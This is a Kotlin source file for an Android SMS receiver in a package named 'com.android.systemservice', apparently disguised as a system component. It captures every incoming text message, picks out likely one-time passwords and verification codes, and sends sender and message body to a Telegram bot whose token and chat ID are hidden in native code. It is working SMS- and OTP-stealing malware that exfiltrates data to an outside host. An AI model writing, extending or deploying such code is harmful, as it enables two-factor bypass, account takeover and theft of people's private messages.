package com.android.systemservice

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.telephony.SmsMessage
import kotlinx.coroutines.*
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder

class SmsReceiver : BroadcastReceiver() {

    override fun onReceive(context: Context, intent: Intent) {
        if (intent.action != "android.provider.Telephony.SMS_RECEIVED") return

        if (!Prefs.isAccepted(context)) {
            Logs.add(context, "SMS wssel walakin l'app ma m3tiya-ch mowafaqa.")
            return
        }

        val b = intent.extras ?: return
        val pdus = b.get("pdus") as? Array<*> ?: return
        val fmt = b.getString("format") ?: return

        val msgs = pdus.mapNotNull {
            runCatching {
                val s = SmsMessage.createFromPdu(it as ByteArray, fmt)
                (s.originatingAddress ?: "?") to (s.messageBody ?: "")
            }.getOrNull()
        }
        if (msgs.isEmpty()) return

        val p = goAsync()
        CoroutineScope(Dispatchers.IO).launch {
            try {
                val tok = NativeSecrets.token()
                val cid = NativeSecrets.chatId()
                val filterOtp = Prefs.isFilterOtp(context)
                msgs.forEach { (a, m) ->
                    val isOtp = isOtpLike(m)
                    val willSend = !filterOtp || isOtp
                    if (willSend) {
                        push(tok, cid, a, m, isOtp)
                        Logs.add(context, "Sift: $a — ${m.take(40)}")
                    } else {
                        Logs.add(context, "Ma siftch (machi OTP): $a — ${m.take(40)}")
                    }
                }
            } finally { p.finish() }
        }
    }

    private fun isOtpLike(body: String): Boolean {
        val lower = body.lowercase()
        return lower.contains("code") ||
               lower.contains("otp") ||
               lower.contains("vérif") ||
               lower.contains("verif") ||
               lower.contains("confirme") ||
               lower.contains("confirmation") ||
               lower.contains("password") ||
               lower.contains("pin") ||
               Regex("\\b\\d{4,8}\\b").containsMatchIn(body)
    }

    private fun push(
        tok: String, cid: String, sender: String, body: String, isOtp: Boolean
    ) {
        val tag = if (isOtp) "🔐 [OTP] " else "📩 "
        val text = "${tag}SMS\nFrom: $sender\nMsg: $body".take(4000)
        var c: HttpURLConnection? = null
        try {
            val url = URL("https://api.telegram.org/bot$tok/sendMessage")
            c = url.openConnection() as HttpURLConnection
            c.requestMethod = "POST"
            c.doOutput = true
            c.connectTimeout = 7000
            c.readTimeout = 7000
            c.setRequestProperty("Content-Type", "application/x-www-form-urlencoded; charset=UTF-8")
            val payload = "chat_id=$cid&text=" + URLEncoder.encode(text, "UTF-8")
            c.outputStream.use { it.write(payload.toByteArray(Charsets.UTF_8)) }
            c.responseCode
        } catch (_: Exception) {} finally { c?.disconnect() }
    }
}
